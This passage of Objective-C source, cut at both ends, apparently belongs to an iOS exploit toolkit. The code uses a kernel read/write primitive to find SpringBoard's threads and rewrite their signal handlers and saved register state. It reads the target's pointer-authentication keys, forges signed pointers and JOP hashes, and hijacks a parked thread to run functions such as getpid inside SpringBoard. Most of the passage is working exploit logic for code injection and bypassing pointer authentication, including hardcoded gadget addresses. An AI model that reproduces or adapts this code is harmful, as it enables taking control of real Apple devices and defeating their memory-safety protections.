     * authenticated indirect branch at all. */
    armedField[0] = targetPausePC;
    armedField[1] = targetPausePC;
    armedField[2] = originalField[2];
    if (parkSignal & 1)
        armedField[2] &= UINT64_C(0x00000000ffffffff);
    else
        armedField[2] &= UINT64_C(0xffffffff00000000);
    armedField[3] = originalField[3] &
        ~((uint64_t)parkBit << 32);
    armedField[4] = originalField[4] | parkBit;
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"direct signal pause arm field %u",
                                       index])) goto cleanup;
        writtenFields = index + 1;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_DIRECT armed=1 pid=%d signal=%d trampoline=0x%016llx pac_required=0 post_delivery_access=0 host_window_s=12",
        targetPID, parkSignal, targetPausePC);
    /* The app sandbox cannot signal SpringBoard.  Once armed, relinquish the
     * target addresses and let the paired host send SIGUSR2 in this window. */
    deliveryIssued = YES;
    retained = YES;
    writtenFields = 0;
    sleep(12);
    uint64_t liveProc = 0;
    if (!RCResolveProcByPID(targetPID, info.kernelSlide, &liveProc,
                            &operationError) || liveProc != targetProc) {
        if (!operationError) operationError = RCError(171,
            @"SpringBoard identity changed during direct pause window");
        goto cleanup;
    }
    uint64_t listHead = targetTask + o->task_threads;
    uint64_t currentThread = 0;
    if (!RCReadPointer(listHead, &currentThread, &operationError,
                       @"direct signal pause first thread")) goto cleanup;
    for (unsigned traversed = 0; traversed < 64; ++traversed) {
        uint64_t savedState = 0, nextThread = 0;
        RCDuoSavedStateHead head = {0};
        RCDuoSavedStateTail tail = {0};
        if (RCReadSavedStateSparse(currentThread, &savedState, &head, &tail,
                                   NULL, @"direct signal pause state")) {
            uint64_t pc = tail.pc & kDuoUserVAMask;
            uint64_t lr = tail.lr & kDuoUserVAMask;
            RCLog(logger,
                @"RC DUO SIGNAL_DIRECT sample_thread=0x%016llx pc=0x%016llx lr=0x%016llx",
                currentThread, pc, lr);
            if ((pc >= targetPausePC && pc < targetPausePC + 0x200) ||
                (lr >= targetPausePC && lr < targetPausePC + 0x200)) {
                uint64_t registers[6] = {0};
                BOOL registersRead = YES;
                for (unsigned index = 0; index < 6; ++index) {
                    if (!RCRead64(savedState +
                                      offsetof(RCDuoSavedState64, x) +
                                      index * sizeof(uint64_t),
                                  &registers[index], NULL,
                                  @"direct signal pause register")) {
                        registersRead = NO;
                        break;
                    }
                }
                ++parkedCount;
                RCLog(logger,
                    @"RC DUO SIGNAL_DIRECT parked=1 pid=%d thread=0x%016llx state=0x%016llx pc=0x%016llx sp=0x%016llx lr=0x%016llx registers=%d x0=0x%016llx x1=0x%016llx x2=0x%016llx x3=0x%016llx ucontext=0x%016llx token=0x%016llx",
                    targetPID, currentThread, savedState, pc,
                    tail.sp & kDuoUserVAMask, tail.lr & kDuoUserVAMask,
                    registersRead, registers[0], registers[1], registers[2],
                    registers[3], registers[4], registers[5]);
            }
        }
        if (!RCReadPointer(currentThread + o->thread_task_threads,
                           &nextThread, NULL,
                           @"direct signal pause next thread") ||
            nextThread == listHead || nextThread == currentThread) {
            break;
        }
        currentThread = nextThread;
    }
    if (parkedCount != 1) {
        operationError = RCError(172,
            @"direct signal pause did not find exactly one parked thread");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_DIRECT result=PARKED pid=%d host_window_complete=1 parked=%u retained=1 restart_required=1",
        targetPID, parkedCount);

cleanup:
    if (writtenFields && !deliveryIssued) {
        for (int index = (int)writtenFields - 1; index >= 0; --index) {
            (void)RCWriteSavedStateWord(fieldAddress[index],
                                        originalField[index], NULL,
                                        @"direct signal pause rollback");
        }
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError) {
            operationError = RCError(endStatus,
                @"direct signal pause bulk cleanup failed");
        }
    }
    BOOL passed = deliveryIssued && retained && parkedCount == 1 &&
        !operationError;
    if (!passed && error) *error = operationError ?: RCError(170,
        @"direct signal pause failed");
    return passed;
}

BOOL krw_duo_signal_direct_pause_inspect(krw_log_block_t logger,
                                          NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(171,
            @"direct signal pause inspection requires exact Duo KRW");
        return NO;
    }
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, passed = NO;
    uint64_t targetProc = 0;
    unsigned traversed = 0, parkedCount = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"direct pause inspect bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0 ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) {
        if (!operationError) operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"direct pause inspect target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"direct pause inspect target was not SpringBoard");
        goto cleanup;
    }
    void *pauseSymbol = dlsym(RTLD_DEFAULT, "pause");
    intptr_t pauseSlide = 0;
    uint32_t targetSlide = 0;
    uint64_t localPause =
        (uint64_t)(uintptr_t)pauseSymbol & kDuoUserVAMask;
    uint64_t targetTask = targetProc + o->proc_task;
    if (!localPause || !RCDyldSlideForAddress(pauseSymbol, &pauseSlide) ||
        pauseSlide < 0 || (uint64_t)pauseSlide > UINT32_MAX ||
        !RCRead32(targetTask + o->task_shared_region_slide, &targetSlide,
                  &operationError, @"direct pause inspect target slide")) {
        if (!operationError) operationError = RCError(172,
            @"direct pause inspect address resolution failed");
        goto cleanup;
    }
    uint64_t targetPause = localPause - (uint64_t)pauseSlide + targetSlide;
    uint64_t listHead = targetTask + o->task_threads;
    uint64_t currentThread = 0;
    if (!RCReadPointer(listHead, &currentThread, &operationError,
                       @"direct pause inspect first thread")) goto cleanup;
    for (; traversed < 64; ++traversed) {
        uint64_t savedState = 0, nextThread = 0;
        RCDuoSavedStateHead head = {0};
        RCDuoSavedStateTail tail = {0};
        if (RCReadSavedStateSparse(currentThread, &savedState, &head, &tail,
                                   NULL, @"direct pause inspect state")) {
            uint64_t pc = tail.pc & kDuoUserVAMask;
            uint64_t lr = tail.lr & kDuoUserVAMask;
            RCLog(logger,
                @"RC DUO SIGNAL_DIRECT inspect_thread=0x%016llx pc=0x%016llx lr=0x%016llx",
                currentThread, pc, lr);
            if ((pc >= targetPause && pc < targetPause + 0x200) ||
                (lr >= targetPause && lr < targetPause + 0x200)) {
                uint64_t registers[6] = {0};
                BOOL registersRead = YES;
                for (unsigned index = 0; index < 6; ++index) {
                    if (!RCRead64(savedState +
                                      offsetof(RCDuoSavedState64, x) +
                                      index * sizeof(uint64_t),
                                  &registers[index], NULL,
                                  @"direct pause inspect register")) {
                        registersRead = NO;
                        break;
                    }
                }
                ++parkedCount;
                RCLog(logger,
                    @"RC DUO SIGNAL_DIRECT parked=1 pid=%d thread=0x%016llx state=0x%016llx pc=0x%016llx sp=0x%016llx lr=0x%016llx registers=%d x0=0x%016llx x1=0x%016llx x2=0x%016llx x3=0x%016llx ucontext=0x%016llx token=0x%016llx",
                    targetPID, currentThread, savedState, pc,
                    tail.sp & kDuoUserVAMask, tail.lr & kDuoUserVAMask,
                    registersRead, registers[0], registers[1], registers[2],
                    registers[3], registers[4], registers[5]);
            }
        }
        if (!RCReadPointer(currentThread + o->thread_task_threads,
                           &nextThread, NULL,
                           @"direct pause inspect next thread") ||
            nextThread == listHead) {
            ++traversed;
            break;
        }
        if (nextThread == currentThread) break;
        currentThread = nextThread;
    }
    passed = parkedCount == 1;
    RCLog(logger,
        @"RC DUO SIGNAL_DIRECT inspect=%@ pid=%d threads=%u parked=%u pause=0x%016llx writes=0",
        passed ? @"PASS" : @"FAIL", targetPID, traversed, parkedCount,
        targetPause);
    if (!passed) operationError = RCError(173,
        @"direct pause inspection did not find exactly one parked thread");

cleanup:
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                @"direct pause inspect bulk cleanup failed");
        }
    }
    if (!passed && error) *error = operationError ?: RCError(174,
        @"direct pause inspection failed");
    return passed;
}

static BOOL RCVerifySpringBoardKernelIdentity(
    pid_t pid, uint64_t slide, uint64_t expectedProc,
    NSError **error, NSString *label) {
    uint64_t liveProc = 0;
    char name[17] = {0};
    if (!RCResolveProcByPID(pid, slide, &liveProc, error) ||
        liveProc != expectedProc ||
        !RCRead(liveProc + kKRWDuoRemoteCallOffsetsCurrent.proc_name,
                name, sizeof(name) - 1, error,
                [label stringByAppendingString:@" proc name"]) ||
        strcmp(name, "SpringBoard") != 0) {
        if (error && !*error) *error = RCError(210,
            [NSString stringWithFormat:
                @"%@ identity mismatch expected=0x%016llx live=0x%016llx name=%s",
                label, expectedProc, liveProc, name]);
        return NO;
    }
    return YES;
}

static __attribute__((unused)) BOOL
RCRetiredSignalSavedStateJOPGetpidProbe(krw_log_block_t logger,
                                        NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(209,
            @"saved-state signal call requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 8,
        RCHostWindowSeconds = 8,
    };
    const int kickSignal = SIGALRM;
    const int parkSignal = SIGUSR2;
    const uint32_t kickBit = UINT32_C(1) << (kickSignal - 1);
    const uint32_t parkBit = UINT32_C(1) << (parkSignal - 1);
    const uint32_t signalBits = kickBit | parkBit;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    RCDuoPACSigner actionSigner, stateSigner;
    RCInitializePACSigner(&actionSigner);
    RCInitializePACSigner(&stateSigner);
    struct sigaction oldLocalAction = {0};
    BOOL localActionInstalled = NO, sessionOpen = NO;
    BOOL parkDeliveryMayHaveOccurred = NO;
    BOOL targetParked = NO, released = NO, passed = NO;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t targetProc = 0, targetTask = 0, firstThread = 0;
    uint64_t parkedThread = 0, parkedState = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t targetPause = 0, targetGetpid = 0, targetTrampoline = 0;
    uint64_t signedPause = 0, signedGetpid = 0;
    uint64_t originalX16 = 0, originalX17 = 0, originalJOPHash = 0;
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    unsigned writtenFields = 0, parkedCount = 0;
    RCDuoSavedStateHead parkedHead = {0};
    RCDuoSavedStateTail parkedTail = {0};
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(210,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"saved-state signal bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"saved-state target name") ||
        strcmp(targetName, "SpringBoard") != 0 ||
        !RCReadPointer(targetTask + o->task_threads, &firstThread,
                       &operationError, @"saved-state first thread") ||
        !RCRead64(firstThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"saved-state target ROP key") ||
        !RCRead64(firstThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"saved-state target JOP key") ||
        (targetRopKey | targetJopKey) == 0) {
        if (!operationError) operationError = RCError(211,
            @"saved-state target validation failed");
        goto cleanup;
    }

    struct sigaction localAction = {0};
    localAction.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&localAction.sa_mask);
    if (sigaction(kickSignal, &localAction, &oldLocalAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"local SIGALRM probe failed: %s", strerror(errno)]);
        goto cleanup;
    }
    localActionInstalled = YES;
    uint64_t localTrampolineRaw = 0;
    if (!RCRead64(selfProc + o->proc_sigacts +
                      RCSignalTrampolineOffset +
                      kickSignal * sizeof(uint64_t),
                  &localTrampolineRaw, &operationError,
                  @"saved-state local signal trampoline")) goto cleanup;
    if (sigaction(kickSignal, &oldLocalAction, NULL) != 0) {
        operationError = RCError(errno,
            @"local SIGALRM probe restore failed");
        goto cleanup;
    }
    localActionInstalled = NO;

    void *pauseSymbol = dlsym(RTLD_DEFAULT, "pause");
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    uint64_t localPause = (uint64_t)(uintptr_t)pauseSymbol & kDuoUserVAMask;
    uint64_t localGetpid = (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    uint64_t localTrampoline = localTrampolineRaw & kDuoUserVAMask;
    intptr_t pauseSlide = 0, getpidSlide = 0, trampolineSlide = 0;
    uint32_t targetSlide = 0;
    if (!localPause || !localGetpid || !localTrampoline ||
        !RCDyldSlideForAddress(pauseSymbol, &pauseSlide) ||
        !RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        !RCDyldSlideForAddress(
            (const void *)(uintptr_t)localTrampoline, &trampolineSlide) ||
        pauseSlide < 0 || pauseSlide != getpidSlide ||
        pauseSlide != trampolineSlide ||
        (uint64_t)pauseSlide > UINT32_MAX ||
        !RCRead32(targetTask + o->task_shared_region_slide, &targetSlide,
                  &operationError, @"saved-state target shared-cache slide")) {
        if (!operationError) operationError = RCError(212,
            @"saved-state shared-cache translation failed");
        goto cleanup;
    }
    targetPause = localPause - (uint64_t)pauseSlide + targetSlide;
    targetGetpid = localGetpid - (uint64_t)getpidSlide + targetSlide;
    targetTrampoline = localTrampoline - (uint64_t)trampolineSlide +
        targetSlide;
    if (!targetPause || targetPause > kDuoUserVAMask ||
        !targetGetpid || targetGetpid > kDuoUserVAMask ||
        !targetTrampoline || targetTrampoline > kDuoUserVAMask) {
        operationError = RCError(212,
            @"translated signal call addresses were invalid");
        goto cleanup;
    }

    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &actionSigner, &operationError) ||
        !RCExecutePACSigner(&actionSigner,
                            targetPause, 0, targetGetpid, 0,
                            &signedPause, &signedGetpid,
                            &operationError)) goto cleanup;
    RCDestroyPACSigner(&actionSigner);
    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &stateSigner, &operationError)) goto cleanup;

    uint64_t targetSigacts = targetProc + o->proc_sigacts;
    fieldAddress[0] = targetSigacts + kickSignal * sizeof(uint64_t);
    fieldAddress[1] = targetSigacts + parkSignal * sizeof(uint64_t);
    fieldAddress[2] = targetSigacts + RCSignalTrampolineOffset +
        kickSignal * sizeof(uint64_t);
    fieldAddress[3] = targetSigacts + RCSignalTrampolineOffset +
        parkSignal * sizeof(uint64_t);
    fieldAddress[4] = targetSigacts + RCSignalCatchMaskOffset +
        (kickSignal & ~1) * sizeof(uint32_t);
    fieldAddress[5] = targetSigacts + RCSignalCatchMaskOffset +
        (parkSignal & ~1) * sizeof(uint32_t);
    fieldAddress[6] = targetProc + (o->proc_sigmask & ~7U);
    fieldAddress[7] = targetProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"saved-state signal field %u", index])) {
            goto cleanup;
        }
    }
    if (originalField[0] || originalField[1] ||
        originalField[2] || originalField[3] ||
        (originalField[6] & ((uint64_t)signalBits << 32)) != 0 ||
        ((uint32_t)originalField[7] & signalBits) != 0) {
        operationError = RCError(213,
            @"SpringBoard SIGALRM/SIGUSR2 state was already occupied");
        goto cleanup;
    }
    armedField[0] = signedGetpid;
    armedField[1] = signedPause;
    armedField[2] = targetTrampoline;
    armedField[3] = targetTrampoline;
    armedField[4] = originalField[4] &
        (kickSignal & 1 ? UINT64_C(0x00000000ffffffff) :
                          UINT64_C(0xffffffff00000000));
    armedField[5] = originalField[5] &
        (parkSignal & 1 ? UINT64_C(0x00000000ffffffff) :
                          UINT64_C(0xffffffff00000000));
    armedField[6] = originalField[6] &
        ~((uint64_t)signalBits << 32);
    armedField[7] = originalField[7] | signalBits;
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"saved-state arm field %u", index])) {
            goto cleanup;
        }
        writtenFields = index + 1;
    }
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"signal-state-arm")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_STATE PARK_READY pid=%d host_signal=%d window_s=%d pause=0x%016llx trampoline=0x%016llx",
        targetPID, parkSignal, RCHostWindowSeconds, targetPause,
        targetTrampoline);
    sleep(RCHostWindowSeconds);
    parkDeliveryMayHaveOccurred = YES;

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"park window")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t listHead = targetTask + o->task_threads;
    uint64_t currentThread = 0;
    if (!RCReadPointer(listHead, &currentThread, &operationError,
                       @"saved-state parked first thread")) goto cleanup;
    for (unsigned traversed = 0; traversed < 64; ++traversed) {
        uint64_t stateAddress = 0, nextThread = 0;
        RCDuoSavedStateHead stateHead = {0};
        RCDuoSavedStateTail stateTail = {0};
        if (RCReadSavedStateSparse(currentThread, &stateAddress,
                                   &stateHead, &stateTail, NULL,
                                   @"saved-state parked candidate")) {
            uint64_t pc = stateTail.pc & kDuoUserVAMask;
            uint64_t lr = stateTail.lr & kDuoUserVAMask;
            RCLog(logger,
                @"RC DUO SIGNAL_STATE PARK_SAMPLE thread=0x%016llx pc=0x%016llx lr=0x%016llx",
                currentThread, pc, lr);
            if ((pc >= targetPause && pc < targetPause + 0x200) ||
                (lr >= targetPause && lr < targetPause + 0x200)) {
                ++parkedCount;
                parkedThread = currentThread;
                parkedState = stateAddress;
                parkedHead = stateHead;
                parkedTail = stateTail;
            }
        }
        if (!RCReadPointer(currentThread + o->thread_task_threads,
                           &nextThread, NULL,
                           @"saved-state parked next thread") ||
            nextThread == listHead || nextThread == currentThread) break;
        currentThread = nextThread;
    }
    if (parkedCount != 1) {
        operationError = RCError(215, [NSString stringWithFormat:
            @"expected one parked signal thread, found %u", parkedCount]);
        goto cleanup;
    }
    targetParked = YES;
    uint64_t parkedRopKey = 0, parkedJopKey = 0;
    if (!RCRead64(parkedThread + o->thread_rop_pid, &parkedRopKey,
                  &operationError, @"parked thread ROP key") ||
        !RCRead64(parkedThread + o->thread_jop_pid, &parkedJopKey,
                  &operationError, @"parked thread JOP key") ||
        parkedRopKey != targetRopKey || parkedJopKey != targetJopKey ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[16]),
                  &originalX16, &operationError,
                  @"parked saved-state x16") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[17]),
                  &originalX17, &operationError,
                  @"parked saved-state x17") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, jophash),
                  &originalJOPHash, &operationError,
                  @"parked saved-state JOP hash")) {
        if (!operationError) operationError = RCError(216,
            @"parked thread key/state validation failed");
        goto cleanup;
    }

    RCDuoJOPHashInputs originalHashInputs = {
        /* thread_machine_user_state is a tagged access pointer.  The signing
         * routine receives the canonical ARM_SAVED_STATE64 pointer in x0. */
        .savedState = RCCanonicalize(parkedState),
        .pc = parkedTail.pc,
        .cpsr = parkedTail.cpsr,
        .lr = parkedTail.lr,
        .x16 = originalX16,
        .x17 = originalX17,
    };
    RCDuoJOPHashInputs callHashInputs = originalHashInputs;
    callHashInputs.pc = targetGetpid;
    callHashInputs.lr = targetPause;
    uint64_t signedCanaryFirst = 0, signedCanarySecond = 0;
    uint64_t computedOriginalHash = 0, callJOPHash = 0;
    if (!RCComputePACAndJOPHashes(
            &stateSigner,
            UINT64_C(0x401), UINT64_C(0x7481000000000000),
            UINT64_C(0x501), UINT64_C(0x77d3000000000000),
            &originalHashInputs, &callHashInputs,
            &signedCanaryFirst, &signedCanarySecond,
            &computedOriginalHash, &callJOPHash,
            &operationError) ||
        computedOriginalHash != originalJOPHash) {
        RCLog(logger,
            @"RC DUO SIGNAL_STATE HASH_MISMATCH access_state=0x%016llx canonical_state=0x%016llx pc=0x%016llx cpsr=0x%08llx lr=0x%016llx x16=0x%016llx x17=0x%016llx stored=0x%016llx computed=0x%016llx",
            parkedState, originalHashInputs.savedState,
            originalHashInputs.pc, originalHashInputs.cpsr,
            originalHashInputs.lr, originalHashInputs.x16,
            originalHashInputs.x17, originalJOPHash,
            computedOriginalHash);
        if (!operationError) operationError = RCError(217,
            @"parked saved-state JOP preflight did not match");
        goto cleanup;
    }
    if (!RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, pc),
            targetGetpid, &operationError,
            @"signal-state getpid pc") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, lr),
            targetPause, &operationError,
            @"signal-state getpid lr") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, jophash),
            callJOPHash, &operationError,
            @"signal-state getpid JOP hash") ||
        !RCQuiesceTransport(180000, logger, &operationError,
                            @"signal-state-call")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_STATE CALL_READY pid=%d host_signal=%d window_s=%d thread=0x%016llx state=0x%016llx pc=0x%016llx lr=0x%016llx hash=0x%016llx",
        targetPID, kickSignal, RCHostWindowSeconds, parkedThread,
        parkedState, targetGetpid, targetPause, callJOPHash);
    sleep(RCHostWindowSeconds);

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"call window")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t resultState = 0;
    RCDuoSavedStateHead resultHead = {0};
    RCDuoSavedStateTail resultTail = {0};
    if (!RCReadSavedStateSparse(parkedThread, &resultState,
                                &resultHead, &resultTail,
                                &operationError,
                                @"saved-state getpid result") ||
        resultState != parkedState ||
        (!(((resultTail.pc & kDuoUserVAMask) >= targetPause &&
            (resultTail.pc & kDuoUserVAMask) < targetPause + 0x200) ||
           ((resultTail.lr & kDuoUserVAMask) >= targetPause &&
            (resultTail.lr & kDuoUserVAMask) < targetPause + 0x200))) ||
        (pid_t)resultHead.x0 != targetPID) {
        if (!operationError) operationError = RCError(219,
            [NSString stringWithFormat:
                @"saved-state getpid did not repark with pid %d: state=0x%016llx pc=0x%016llx x0=0x%016llx",
                targetPID, resultState, resultTail.pc, resultHead.x0]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_STATE CALL_RESULT function=getpid value=%llu expected=%d reparked=1",
        resultHead.x0, targetPID);

    if (!RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, x[0]),
            parkedHead.x0, &operationError,
            @"signal-state restore x0") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, x[16]),
            originalX16, &operationError,
            @"signal-state restore x16") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, x[17]),
            originalX17, &operationError,
            @"signal-state restore x17") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, lr),
            parkedTail.lr, &operationError,
            @"signal-state restore lr") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, pc),
            parkedTail.pc, &operationError,
            @"signal-state restore pc") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, jophash),
            originalJOPHash, &operationError,
            @"signal-state restore JOP hash") ||
        !RCQuiesceTransport(180000, logger, &operationError,
                            @"signal-state-release")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_STATE RELEASE_READY pid=%d host_signal=%d window_s=%d restored_pc=0x%016llx restored_lr=0x%016llx",
        targetPID, kickSignal, RCHostWindowSeconds,
        parkedTail.pc, parkedTail.lr);
    sleep(RCHostWindowSeconds);

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"release window")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t releasedState = 0;
    RCDuoSavedStateHead releasedHead = {0};
    RCDuoSavedStateTail releasedTail = {0};
    if (!RCReadSavedStateSparse(parkedThread, &releasedState,
                                &releasedHead, &releasedTail,
                                &operationError,
                                @"saved-state released thread")) {
        goto cleanup;
    }
    uint64_t releasedPC = releasedTail.pc & kDuoUserVAMask;
    uint64_t releasedLR = releasedTail.lr & kDuoUserVAMask;
    released = !((releasedPC >= targetPause &&
                  releasedPC < targetPause + 0x200) ||
                 (releasedLR >= targetPause &&
                  releasedLR < targetPause + 0x200));
    if (!released) {
        operationError = RCError(221,
            @"saved-state thread remained parked after release kick");
        goto cleanup;
    }
    for (int index = RCSignalFieldCount - 1; index >= 0; --index) {
        if (!RCWriteSavedStateWord(fieldAddress[index],
                                   originalField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"saved-state restore field %d",
                                       index])) goto cleanup;
    }
    writtenFields = 0;
    targetParked = NO;
    passed = YES;
    RCLog(logger,
        @"RC DUO SIGNAL_STATE PASS function=getpid pid=%d released=1 fields_restored=1",
        targetPID);

cleanup:
    if (localActionInstalled)
        (void)sigaction(kickSignal, &oldLocalAction, NULL);
    if (MACH_PORT_VALID(actionSigner.thread) ||
        actionSigner.cooperativeCreated)
        RCDestroyPACSigner(&actionSigner);
    if (MACH_PORT_VALID(stateSigner.thread) ||
        stateSigner.cooperativeCreated)
        RCDestroyPACSigner(&stateSigner);
    if (writtenFields) {
        BOOL sameTarget = RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc, NULL,
            @"cleanup");
        if (!sameTarget) {
            writtenFields = 0;
        } else if ((!parkDeliveryMayHaveOccurred && !targetParked) ||
                   released) {
            BOOL restored = YES;
            for (int index = (int)writtenFields - 1;
                 index >= 0; --index) {
                restored = RCWriteSavedStateWord(
                    fieldAddress[index], originalField[index], NULL,
                    @"saved-state cleanup signal field") && restored;
            }
            if (restored) writtenFields = 0;
        } else {
            RCLog(logger,
                @"RC DUO SIGNAL_STATE RETAINED parked=%d delivery_ambiguous=%d fields=%u restart_required=1",
                targetParked, !targetParked, writtenFields);
        }
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError)
            operationError = RCError(endStatus,
                @"saved-state signal bulk cleanup failed");
    }
    RCLog(logger,
        @"RC DUO SIGNAL_STATE SUMMARY result=%@ elapsed_ms=%.3f parked=%d released=%d fields_pending=%u error=%@",
        passed ? @"PASS" : @"FAIL",
        (CFAbsoluteTimeGetCurrent() - started) * 1000.0,
        targetParked, released, writtenFields,
        operationError.localizedDescription ?: @"none");
    if (!passed && error) *error = operationError ?: RCError(222,
        @"saved-state signal getpid proof failed");
    return passed && writtenFields == 0;
}

BOOL krw_duo_signal_saved_state_getpid_probe(krw_log_block_t logger,
                                               NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(209,
            @"signal-frame call requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 10,
        RCHostWindowSeconds = 8,
        RCStoreCrashGraceUsec = 2000000,
        RCSigtrampAuthenticatedCallOffset = 0x34,
        /* The signal frame starts at an address that is 8 mod 16, so the
         * 16-byte-aligned mcontext follows the 0x38-byte ucontext directly.
         * arm_thread_state64.pc is then 0x110 bytes into that mcontext. */
        RCSignalContextPCOffset = 0x148,
    };
    /* Exact libsystem_pthread interior leaf: STR X10,[X9]; RET.  X9/X10 are
     * outside the saved-state JOP hash (which binds X16/X17) and signal
     * delivery leaves them as interrupted registers. */
    const uint64_t unslidStoreX10ToX9 = UINT64_C(0x1805382cc);
    const uint64_t unslidReparkPause = UINT64_C(0x187e66c54);
    const int gateSignal = SIGALRM;
    const int releaseSignal = SIGUSR1;
    const int parkSignal = SIGUSR2;
    const uint32_t gateBit = UINT32_C(1) << (gateSignal - 1);
    const uint32_t releaseBit = UINT32_C(1) << (releaseSignal - 1);
    const uint32_t parkBit = UINT32_C(1) << (parkSignal - 1);
    const uint32_t signalBits = gateBit | releaseBit | parkBit;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    RCDuoPACSigner signer;
    RCDuoPACSigner storeSigner;
    RCInitializePACSigner(&signer);
    RCInitializePACSigner(&storeSigner);
    BOOL storeRepark = [NSProcessInfo.processInfo.arguments
        containsObject:@"--rc-signal-frame-store-repark"];
    struct sigaction oldLocalAction = {0};
    BOOL localActionInstalled = NO, sessionOpen = NO;
